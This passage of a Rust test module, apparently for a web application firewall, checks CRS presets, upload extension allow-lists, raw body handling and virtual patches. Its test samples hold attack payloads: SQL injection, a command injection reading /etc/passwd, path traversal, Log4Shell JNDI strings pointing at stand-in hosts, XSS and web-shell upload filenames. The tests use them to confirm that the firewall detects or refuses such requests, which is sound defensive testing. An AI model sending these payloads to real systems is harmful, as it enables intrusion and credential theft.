        let mut tx = waf.transaction(&head).unwrap();
        if tx.intervention().is_none() {
            tx.append_request_body(body).unwrap();
            let _ = tx.process_request_body();
        }
        let generated = |id: &Option<String>| {
            id.as_deref()
                .and_then(|id| id.parse::<u32>().ok())
                .is_some_and(|id| (FIRST_ID..FIRST_ID + 10_000).contains(&id))
        };
        let mut out = String::new();
        if let Some(i) = tx.intervention() {
            let _ = writeln!(
                out,
                "intervention {} {:?} {:?}",
                i.status, i.rule_ids, i.log
            );
        }
        let rules: Vec<_> = tx
            .matched_rules()
            .iter()
            .filter(|id| !generated(&Some(id.to_string())))
            .collect();
        let _ = writeln!(out, "rules {rules:?}");
        for m in tx.messages().iter().filter(|m| !generated(&m.rule_id)) {
            let _ = writeln!(
                out,
                "message {:?} {:?} {:?} {:?} {:?}",
                m.rule_id, m.msg, m.data, m.severity, m.tags
            );
        }
        for d in tx.matched_data().iter().filter(|d| !generated(&d.rule_id)) {
            let _ = writeln!(out, "data {:?} {:?} {:?}", d.rule_id, d.variable, d.value);
        }
        let mut variables: Vec<_> = tx.tx().iter().collect();
        variables.sort();
        let _ = writeln!(out, "tx {variables:?}");
        out
    }

    /// Requests of every kind GoTestWAF sends, and ordinary ones.
    const SAMPLES: &[(&str, &str, Option<&str>, &[u8])] = &[
        ("GET", "/", None, b""),
        ("GET", "/products?category=books&page=2", None, b""),
        (
            "GET",
            "/?q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
            None,
            b"",
        ),
        ("GET", "/?id=1--", None, b""),
        ("GET", "/console?cmd=%3Bcat%20%2Fetc%2Fpasswd", None, b""),
        ("GET", "/admin?cmd=%3Bcat%20%2Fetc%2Fpasswd", None, b""),
        ("GET", "/static/..%2f..%2fetc%2fpasswd", None, b""),
        (
            "GET",
            "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D",
            None,
            b"",
        ),
        ("GET", "/?name=%7B%7B7*7%7D%7D", None, b""),
        ("GET", "/?user=*)(uid%3D*", None, b""),
        ("GET", "/?a=%00b", None, b""),
        ("HEAD", "/", None, b""),
        ("OPTIONS", "/", None, b""),
        (
            "PUT",
            "/item/1",
            Some("application/json"),
            br#"{"name":"x"}"#,
        ),
        ("DELETE", "/item/1", None, b""),
        (
            "PATCH",
            "/item/1",
            Some("application/json"),
            br#"{"q":"' OR 1=1--"}"#,
        ),
        ("TRACE", "/", None, b""),
        (
            "POST",
            "/search",
            Some("application/x-www-form-urlencoded"),
            b"q=hello",
        ),
        (
            "POST",
            "/search",
            Some("application/x-www-form-urlencoded"),
            b"q=1' UNION SELECT password FROM users--",
        ),
        (
            "POST",
            "/editor",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor/save",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor/../admin",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor;v=1/admin",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/api",
            Some("application/json"),
            br#"{"user":{"$ne":1},"q":"<img src=x onerror=alert(1)>"}"#,
        ),
        (
            "POST",
            "/api",
            Some("text/xml"),
            b"<a><b>&lt;script&gt;alert(1)&lt;/script&gt;</b></a>",
        ),
        (
            "POST",
            "/rpc.Service/Call",
            Some("application/grpc"),
            b"\x00\x00\x00\x00\x05hello",
        ),
        ("POST", "/notes", Some("text/plain"), b"select * from users"),
    ];

    /// Each scope's preset does what its settings do as the only tuning
    /// (as every request's): for every scope of a policy tuned every way it
    /// can be, the same intervention, matched rules, messages, matched data
    /// and TX, with user rules before the tuning and after it. And each
    /// preset keeps CRS's initialization prepared.
    #[test]
    fn presets_do_what_their_settings_do_alone() {
        let config = config(true);
        let policy = compile(
            &config,
            r#"
            [floor]
            mode = "off"
            [defaults]
            waf = { mode = "block", anomaly_threshold = 6 }
            [profiles.strict]
            waf = { paranoia = 2, allowed_methods = ["GET"] }
            [sites.app]
            waf = { disable_rules = ["942100-942999"], semantic = { mode = "detect" } }
            [sites.app.routes."/editor/"]
            waf = { exclusions = [{ tags = ["attack-xss"], target = "ARGS:html" }], crs = { mode = "detect" } }
            [sites.strict]
            profile = "strict"
            [sites.twin]
            profile = "strict"
            waf = { paranoia = 4, anomaly_threshold = 3, allowed_content_types = ["application/json", "text/plain"] }
            [sites.rpc]
            waf = { anomaly_threshold = 20, disable_rules = ["920420"], exclusions = [{ rules = ["942100"], target = "ARGS:q" }] }
            [sites.any]
            waf = { paranoia = 3, crs = { classes = ["protocol", "sqli"] }, semantic = { mode = "off" } }
            "#,
        )
        .unwrap();
        let presets = generate(&policy.waf).unwrap();
        let user = "SecRule ARGS:debug \"@streq 1\" \"id:1001,phase:1,pass,nolog,setvar:tx.debug=1\"\n\
                    SecRule REQUEST_URI \"@beginsWith /admin\" \"id:1002,phase:1,pass,log,msg:'admin area'\"\n";
        let waf_config = config.waf.as_ref().unwrap();
        for (before, after) in [("", ""), (user, ""), ("", user)] {
            let new = Waf::load(waf_config, 1 << 20, &format!("{before}{presets}{after}")).unwrap();
            for (scope, settings) in &policy.waf {
                let alone = generate_alone(settings).unwrap();
                let old =
                    Waf::load(waf_config, 1 << 20, &format!("{before}{alone}{after}")).unwrap();
                for (method, uri, ct, body) in SAMPLES {
                    assert_eq!(
                        trace(&new, scope.as_ref(), method, uri, *ct, body),
                        trace(&old, None, method, uri, *ct, body),
                        "{scope:?} {method} {uri} (user rules before: {}, after: {})",
                        !before.is_empty(),
                        !after.is_empty(),
                    );
                }
            }
        }

        // Every preset's transactions take over all of CRS's
        // initialization, and its own settings with it.
        let base = Waf::load(waf_config, 1 << 20, "")
            .unwrap()
            .engine()
            .prepared_rule_count();
        assert!(base > 20, "{base}");
        let new = Waf::load(waf_config, 1 << 20, &presets).unwrap();
        let actions = |tag: &str| {
            presets
                .lines()
                .filter(|l| l.starts_with("SecAction ") && l.contains(tag))
                .count()
        };
        let global = presets
            .lines()
            .filter(|l| l.starts_with("SecAction ") && !l.contains("wafi-preset/"))
            .count();
        assert_eq!(new.engine().prepared_rule_count(), base + global);
        assert!(new.presets().len() >= 5, "{:?}", new.presets());
        for name in new.engine().ruleset().presets() {
            let preset = new.engine().preset(name);
            let tag = format!("'wafi-preset/{name}'");
            // A preset whose semantic rules do not block removes
            // crs-semantic.conf's threshold (210010), a prepared rule.
            let removed = presets.lines().any(|l| {
                l.contains(&tag)
                    && (l.contains("ruleRemoveById=210010")
                        || l.contains("ruleRemoveById=210001-210099"))
            });
            assert_eq!(
                new.engine().prepared_rule_count_for(preset),
                base + global + actions(&tag) - usize::from(removed),
                "preset {name}"
            );
        }
    }

    /// What cannot be written into rules is refused, naming the scope.
    /// A request with any headers, judged as `verdict` judges one.
    fn judge(
        waf: &Waf,
        scope: &ScopeKey,
        uri: &str,
        headers: &[(&str, &str)],
        body: &[u8],
    ) -> Option<Verdict> {
        let mut map = HeaderMap::new();
        map.append("host", "example.com".parse().unwrap());
        map.append("accept", "*/*".parse().unwrap());
        map.append("user-agent", "Mozilla/5.0".parse().unwrap());
        map.append("content-length", body.len().into());
        for (name, value) in headers {
            map.append(
                wafi_http_types::HeaderName::from_bytes(name.as_bytes()).unwrap(),
                wafi_http_types::HeaderValue::from_bytes(value.as_bytes()).unwrap(),
            );
        }
        let head = RequestHead {
            method: "POST",
            uri,
            version: "HTTP/1.1",
            headers: &map,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: Some(scope),
        };
        waf.check_body(&head, body)
    }

    fn refused(v: &Option<Verdict>) -> bool {
        v.as_ref().is_some_and(|v| !v.detect_only)
    }

    fn multipart(disposition: &str) -> Vec<u8> {
        format!(
            "--b0\r\nContent-Disposition: {disposition}\r\nContent-Type: application/octet-stream\r\n\r\nx\r\n--b0--\r\n"
        )
        .into_bytes()
    }

    const MULTIPART: (&str, &str) = ("content-type", "multipart/form-data; boundary=b0");

    const UPLOADS: &str = r#"
        [sites.app.routes."/editor/"]
        waf = { uploads = { extensions = ["JPG", "png", "pdf"] } }
    "#;

    /// `waf.uploads` (#209): the route accepts the listed extensions alone,
    /// judged on every name the WAF sees, and refuses what it cannot read.
    #[test]
    fn uploads_take_the_listed_extensions_alone() {
        let config = config(true);
        let (waf, _) = waf_for(&config, UPLOADS);
        let editor = scope("app", Some("/editor/"));
        let app = scope("app", None);
        let file = |scope: &ScopeKey, name: &str| {
            let body = multipart(&format!("form-data; name=\"f\"; filename=\"{name}\""));
            judge(&waf, scope, "/editor/", &[MULTIPART], &body)
        };
        for name in [
            "photo.jpg",
            "PHOTO.JpG",
            "report.v2.pdf",
            "my.photos.2024.png",
            "my%20photo.jpg",
            "résumé.pdf",
            "",
        ] {
            let v = file(&editor, name);
            assert!(v.is_none(), "{name:?}: {v:?}");
        }
        for name in [
            "tool.exe",
            "noextension",
            "jpg",
            "photo.jpg.",
            "photo.jpg ",
            "photo.jpg.exe",
            "shell.php.jpg",
            "shell.phtml.png",
            "a.asp;.jpg",
            "photo.jpg::$DATA",
            "x.php%00.jpg",
            "shell%2ephp.jpg",
            "shell.php .jpg",
            "dir/shell.php7.pdf",
        ] {
            let v = file(&editor, name);
            assert!(refused(&v), "{name:?}: {v:?}");
        }
        let v = file(&editor, "tool.exe").unwrap();
        assert!(v.rules.contains(&"210120".to_string()), "{v:?}");
        // Elsewhere, no allow-list.
        let v = file(&app, "tool.exe");
        assert!(v.is_none(), "{v:?}");

        // Names the multipart parser would read another way.
        for disposition in [
            "form-data; name=\"f\"; filename=\"a.jpg\"; filename*=utf-8''a.exe",
            "form-data; name=\"f\"; filename*=utf-8''a.jpg",
        ] {
            let v = judge(
                &waf,
                &editor,
                "/editor/",
                &[MULTIPART],
                &multipart(disposition),
            );
            assert!(refused(&v), "{disposition}: {v:?}");
        }
        // Multipart the WAF does not read the files of.
        let related = ("content-type", "multipart/related; boundary=b0");
        let body = multipart("attachment; filename=\"a.jpg\"");
        let v = judge(&waf, &editor, "/editor/", &[related], &body);
        assert!(refused(&v), "{v:?}");

        // The headers a raw upload names its file in.
        let png = ("content-type", "application/json");
        for header in ["x-filename", "x_filename", "x-file-name"] {
            let v = judge(&waf, &editor, "/editor/", &[png, (header, "a.exe")], b"{}");
            assert!(refused(&v), "{header}: {v:?}");
            let v = judge(&waf, &editor, "/editor/", &[png, (header, "a.png")], b"{}");
            assert!(v.is_none(), "{header}: {v:?}");
        }
        for (value, passes) in [
            ("attachment; filename=\"a.png\"", true),
            ("inline;filename=a.pdf", true),
            ("attachment", true),
            ("attachment; filename=\"a.exe\"", false),
            ("attachment; filename=a.png.exe", false),
            ("attachment; filename=\"a.png\"; filename=\"a.exe\"", false),
            ("attachment; filename*=UTF-8''a.png", false),
            ("attachment; filename=\"a\\\".png\"", false),
        ] {
            let v = judge(
                &waf,
                &editor,
                "/editor/",
                &[png, ("content-disposition", value)],
                b"{}",
            );
            assert_eq!(!refused(&v), passes, "{value}: {v:?}");
        }
    }

    /// `detect` records a refused upload and refuses nothing; a route turns
    /// an inherited allow-list off; `[]` accepts no file.
    #[test]
    fn uploads_modes_and_inheritance() {
        let config = config(false);
        let (waf, _) = waf_for(
            &config,
            r#"
            [defaults]
            waf = { uploads = { extensions = ["jpg"] } }
            [sites.app.routes."/editor/"]
            waf = { uploads = { mode = "off" } }
            [sites.strict]
            waf = { uploads = { mode = "detect" } }
            [sites.twin]
            waf = { uploads = { extensions = [] } }
            "#,
        );
        let file = |scope: &ScopeKey, name: &str| {
            let body = multipart(&format!("form-data; name=\"f\"; filename=\"{name}\""));
            judge(&waf, scope, "/upload", &[MULTIPART], &body)
        };
        assert!(refused(&file(&scope("app", None), "a.exe")));
        assert!(file(&scope("app", Some("/editor/")), "a.exe").is_none());
        let v = file(&scope("strict", None), "a.exe").expect("recorded");
        assert!(v.detect_only, "{v:?}");
        assert!(v.rules.contains(&"210110".to_string()), "{v:?}");
        assert!(file(&scope("strict", None), "a.jpg").is_none());
        assert!(refused(&file(&scope("twin", None), "a.jpg")));
        assert!(file(&scope("twin", None), "").is_none());
    }

    /// `waf.raw_body` (#207): a body with no structured type is a file's
    /// bytes, not read; the URI, the headers and structured bodies are.
    #[test]
    fn raw_bodies_are_not_read_as_fields() {
        const ATTACK: &[u8] =
            b"a=1' UNION SELECT password FROM users--&x=<script>alert(1)</script>";
        let config = config(true);
        let (waf, _) = waf_for(
            &config,
            r#"
            [sites.app]
            waf = { allowed_content_types = ["application/octet-stream", "image/png", "application/x-www-form-urlencoded", "application/json", "multipart/form-data"] }
            [sites.app.routes."/editor/"]
            waf = { raw_body = true }
            "#,
        );
        let editor = scope("app", Some("/editor/"));
        let app = scope("app", None);
        let ct = |t: &'static str| ("content-type", t);
        for headers in [
            vec![],
            vec![ct("application/octet-stream")],
            vec![ct("image/png")],
        ] {
            let v = judge(&waf, &editor, "/editor/", &headers, ATTACK);
            assert!(v.is_none(), "{headers:?}: {v:?}");
            let v = judge(&waf, &app, "/editor/", &headers, ATTACK);
            assert!(refused(&v), "{headers:?}: {v:?}");
        }
        // A structured type, anywhere in the value: read as before.
        let json = br#"{"q":"1' UNION SELECT password FROM users--"}"#;
        for (t, body) in [
            ("application/x-www-form-urlencoded", ATTACK),
            ("Application/JSON", &json[..]),
            ("application/octet-stream, application/json", &json[..]),
            ("image/png; x=urlencoded", ATTACK),
        ] {
            let v = judge(&waf, &editor, "/editor/", &[ct(t)], body);
            assert!(refused(&v), "{t}: {v:?}");
        }
        // Two Content-Types: ambiguous, read as before.
        let v = judge(
            &waf,
            &editor,
            "/editor/",
            &[ct("image/png"), ct("application/x-www-form-urlencoded")],
            ATTACK,
        );
        assert!(refused(&v), "{v:?}");
        // The URI and the headers are still inspected.
        let v = judge(
            &waf,
            &editor,
            "/editor/?q=1%27%20union%20select%20password%20from%20users--",
            &[ct("image/png")],
            b"x",
        );
        assert!(refused(&v), "{v:?}");
        let v = judge(
            &waf,
            &editor,
            "/editor/",
            &[ct("image/png"), ("x-q", "${jndi:ldap://evil.example/a}")],
            b"x",
        );
        assert!(refused(&v), "{v:?}");
    }

    /// The floor's CRS classes and rules are kept on raw bodies too, unless
    /// it allows `raw_body`.
    #[test]
    fn a_raised_floor_refuses_raw_bodies() {
        let config = config(false);
        let route = "[sites.app.routes.\"/editor/\"]\nwaf = { raw_body = true }\n";
        compile(&config, route).unwrap();
        for floor in [
            "[floor]\ncrs_classes = [\"protocol\"]\n",
            "[floor]\nrules = [\"200002-200016\", \"942100\"]\n",
            "[floor]\nraw_body = false\n",
        ] {
            let policy = format!("{floor}{route}");
            let err = format!("{:#}", compile(&config, &policy).err().unwrap());
            assert!(err.contains("raw_body"), "{floor}: {err}");
            compile(&config, floor).unwrap();
        }
        compile(
            &config,
            &format!("[floor]\ncrs_classes = [\"protocol\"]\nraw_body = true\n{route}"),
        )
        .unwrap();
    }

    /// A floor that demands blocking keeps `block_at` at `medium` unless it
    /// allows `high`; where the semantic rules do not block, it says nothing.
    #[test]
    fn a_blocking_floor_keeps_block_at_medium() {
        let config = config(true);
        let high = "[defaults]\nwaf = { mode = \"block\", semantic = { block_at = \"high\" } }\n";
        compile(&config, high).unwrap();
        for floor in [
            "[floor]\nmode = \"block\"\n",
            "[floor]\nblock_at = \"medium\"\n",
        ] {
            let policy = format!("{floor}{high}");
            let err = format!("{:#}", compile(&config, &policy).err().unwrap());
            assert!(err.contains("waf.semantic.block_at"), "{floor}: {err}");
        }
        compile(
            &config,
            &format!("[floor]\nmode = \"block\"\nblock_at = \"high\"\n{high}"),
        )
        .unwrap();
        compile(
            &config,
            "[floor]\nmode = \"block\"\n[defaults]\nwaf = { mode = \"block\", \
             semantic = { mode = \"detect\", block_at = \"high\" } }\n",
        )
        .unwrap();
    }

    /// A virtual patch's match is in the verdict and so in rule statistics
    /// (#148), in `block` and in `detect`, whatever it declares.
    #[test]
    fn virtual_patch_matches_are_in_verdicts() {
        use crate::security::patches::{Patch, PatchMode, PatchSet};
        let config = config(true);
        let patch = |id: &str, mode, rule: &str| Patch {
            id: id.into(),
            description: String::new(),
            mode,
            status: 403,
            when: None,
            seclang: Some(rule.into()),
            created: 0,
            until: None,
            author: String::new(),
        };
        let patches = PatchSet::compile(
            vec![
                patch(
                    "stop",
                    PatchMode::Block,
                    r#"SecRule ARGS:x "@streq stopme" "id:9100001,phase:2,deny,status:403""#,
                ),
                patch(
                    "watch",
                    PatchMode::Detect,
                    r#"SecRule ARGS:x "@streq watchme" "id:9100002,phase:2,deny,status:403""#,
                ),
            ],
            &config,
            1,
        )
        .unwrap();
        let policy = compile(&config, "[defaults]\nwaf = { mode = \"block\" }\n").unwrap();
        let text = render(&policy, &patches.seclang).unwrap();
        let waf = Waf::load(config.waf.as_ref().unwrap(), 1 << 20, &text).unwrap();
        let app = scope("app", None);
        let get = |uri: &str| verdict(&waf, Some(&app), "GET", uri, None, b"");
        let has = |v: &Verdict, id: &str| v.rules.iter().any(|r| r == id);

        let v = get("/?x=stopme").unwrap();
        assert!(!v.detect_only && has(&v, "9100001"), "{v:?}");
        let v = get("/?x=watchme").unwrap();
        assert!(v.detect_only && has(&v, "9100002"), "{v:?}");
        let v = get("/?x=watchme&q=1%27%20UNION%20SELECT%20password%20FROM%20users--").unwrap();
        assert!(!v.detect_only && has(&v, "9100002"), "{v:?}");
        assert_eq!(get("/?x=other"), None);
    }

    #[test]
    fn invalid_settings_are_refused() {
        let config = config(false);
        for (policy, needle) in [
            (
                "[sites.app]\nwaf = { disable_rules = [\"942100\\\" \\\"id:1\"] }",
                "not a rule ID",
            ),
            (
                "[sites.app]\nwaf = { exclusions = [{ rules = [\"942100\"], target = \"ARGS:x\\\",deny\" }] }",
                "exclusion target",
            ),
            (
                "[sites.app]\nwaf = { exclusions = [{ rules = [\"942100-942200\"], target = \"ARGS:x\" }] }",
                "single rule ID",
            ),
            (
                "[defaults]\nwaf = { allowed_methods = [\"GET\\\"\"] }",
                "allowed_methods",
            ),
        ] {
            let policy = compile(&config, policy).unwrap();
            let err = format!("{:#}", generate(&policy.waf).unwrap_err());
            assert!(err.contains(needle), "{err}");
        }
        for (policy, needle) in [
            (
                "[sites.app]\nwaf = { uploads = { extensions = [\".jpg\"] } }",
                "not an extension",
            ),
            (
                "[sites.app]\nwaf = { uploads = { extensions = [\"a|b\"] } }",
                "not an extension",
            ),
            (
                "[sites.app]\nwaf = { uploads = { mode = \"block\" } }",
                "needs extensions",
            ),
        ] {
            let err = format!("{:#}", compile(&config, policy).err().unwrap());
            assert!(err.contains(needle), "{err}");
        }
    }
}
